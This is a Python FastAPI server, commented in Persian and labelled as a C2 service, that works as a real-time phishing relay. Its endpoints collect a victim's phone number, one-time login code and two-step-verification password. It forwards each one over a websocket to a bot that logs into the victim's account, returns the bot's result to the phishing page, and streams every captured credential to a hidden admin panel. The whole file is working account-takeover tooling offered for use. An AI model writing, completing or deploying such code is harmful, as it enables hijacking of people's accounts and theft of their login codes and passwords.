import uvicorn
import asyncio
import uuid
from fastapi import APIRouter, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse
from pydantic import BaseModel
from typing import List, Dict, Optional

app = APIRouter(prefix="/c2")

# مدل‌های داده
class PhoneRequest(BaseModel):
    phone: str

class OTPRequest(BaseModel):
    token: str
    otp: str

class TwoFaRequest(BaseModel):
    token: str
    fa2: str

# 🗄️ دیتابیس موقت برای ذخیره جلسات
# ساختار: {token: {"phone": "...", "otp": "...", "fa2": "...", "status": "..."}}
sessions: Dict[str, dict] = {}

# 📡 مدیر وب‌سوکت برای ادمین (فقط خواندن)
class AdminManager:
    def __init__(self): self.active_connections: List[WebSocket] = []
    async def connect(self, websocket: WebSocket):
        await websocket.accept()
        self.active_connections.append(websocket)
    def disconnect(self, websocket: WebSocket):
        if websocket in self.active_connections: self.active_connections.remove(websocket)
    async def broadcast(self, message: dict):
        for connection in self.active_connections:
            try: await connection.send_json(message)
            except: pass

# 🤖 مدیر وب‌سوکت برای ربات (کنترلر)
class ClientManager:
    def __init__(self):
        self.client_ws: Optional[WebSocket] = None
        self.future: Optional[asyncio.Future] = None
    
    async def connect(self, websocket: WebSocket):
        await websocket.accept()
        self.client_ws = websocket
        print("[C2] Client (Bot) Connected!")
    
    def disconnect(self, websocket: WebSocket):
        if self.client_ws == websocket:
            self.client_ws = None
            print("[C2] Client (Bot) Disconnected!")

    async def send_action(self, action: str, data: dict):
        if self.client_ws:
            await self.client_ws.send_json({"action": action, **data})
        else:
            print("[ERROR] No client connected to process action!")

admin_manager = AdminManager()
client_manager = ClientManager()

# ==========================================
# ۱. API ها (برای فرانت‌اند)
# ==========================================

@app.post("/api/send-phone")
async def receive_phone(req: PhoneRequest):
    token = str(uuid.uuid4())
    sessions[token] = {"phone": req.phone, "status": "awaiting_otp"}
    
    # ارسال به پنل ادمین برای لاگ
    await admin_manager.broadcast({"type": "phone", "data": req.phone})
    
    # ارسال به ربات برای ارسال کد
    await client_manager.send_action("request_otp", {"phone": req.phone, "token": token})
    
    return {"success": True, "token": token}

@app.post("/api/send-otp")
async def receive_otp(req: OTPRequest):
    if req.token not in sessions: return {"success": False, "message": "توکن نامعتبر"}
    
    sessions[req.token]["otp"] = req.otp
    sessions[req.token]["status"] = "awaiting_client_check_otp"
    
    # ارسال به پنل ادمین
    await admin_manager.broadcast({"type": "otp", "data": {"phone": sessions[req.token]["phone"], "otp": req.otp}})
    
    # ارسال به ربات و منتظر ماندن برای جواب (آیا رمز دوم میخواد یا نه)
    client_manager.future = asyncio.Future()
    await client_manager.send_action("submit_otp", {"token": req.token, "otp": req.otp})
    
    try:
        # ربات باید حداکثر تا ۱۰ ثانیه جواب بده
        result = await asyncio.wait_for(client_manager.future, timeout=10.0)
        return result
    except asyncio.TimeoutError:
        return {"success": False, "message": "خطای سرور (پاسخی از کلاینت نرسید)"}

@app.post("/api/send-2fa")
async def receive_2fa(req: TwoFaRequest):
    if req.token not in sessions: return {"success": False, "message": "توکن نامعتبر"}
    
    sessions[req.token]["fa2"] = req.fa2
    sessions[req.token]["status"] = "awaiting_client_check_2fa"
    
    await admin_manager.broadcast({"type": "2fa", "data": {"phone": sessions[req.token]["phone"], "fa2": req.fa2}})
    
    client_manager.future = asyncio.Future()
    await client_manager.send_action("submit_2fa", {"token": req.token, "fa2": req.fa2})
    
    try:
        result = await asyncio.wait_for(client_manager.future, timeout=10.0)
        return result
    except asyncio.TimeoutError:
        return {"success": False, "message": "خطای سرور"}

# ==========================================
# ۲. وب‌سوکت‌ها
# ==========================================

# 📺 وب‌سوکت ادمین (عمومی، فقط لاگ)
@app.websocket("/ws")
async def admin_ws_endpoint(websocket: WebSocket):
    await admin_manager.connect(websocket)
    try:
        await websocket.send_json({"type": "init_history", "data": {"phones": [], "otps": []}})
        while True: await websocket.receive_text()
    except WebSocketDisconnect: admin_manager.disconnect(websocket)
    except Exception: admin_manager.disconnect(websocket)

# 🤖 وب‌سوکت کلاینت (کنترلر، برای VPS)
@app.websocket("/ws/c")
async def client_ws_endpoint(websocket: WebSocket):
    await client_manager.connect(websocket)
    try:
        while True:
            data = await websocket.receive_json()
            
            # دریافت پاسخ از ربات
            if data.get("type") == "result":
                if client_manager.future and not client_manager.future.done():
                    client_manager.future.set_result(data.get("data", {}))
                    
    except WebSocketDisconnect: client_manager.disconnect(websocket)
    except Exception as e: 
        print(f"Client WS Error: {e}")
        client_manager.disconnect(websocket)

# (کدهای ADMIN_PANEL_HTML را دقیقاً مثل قبل اینجا قرار بده...)
ADMIN_PANEL_HTML = """...""" 

@app.get("/admin/1020", response_class=HTMLResponse)
async def admin_panel(): return ADMIN_PANEL_HTML

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=8000)
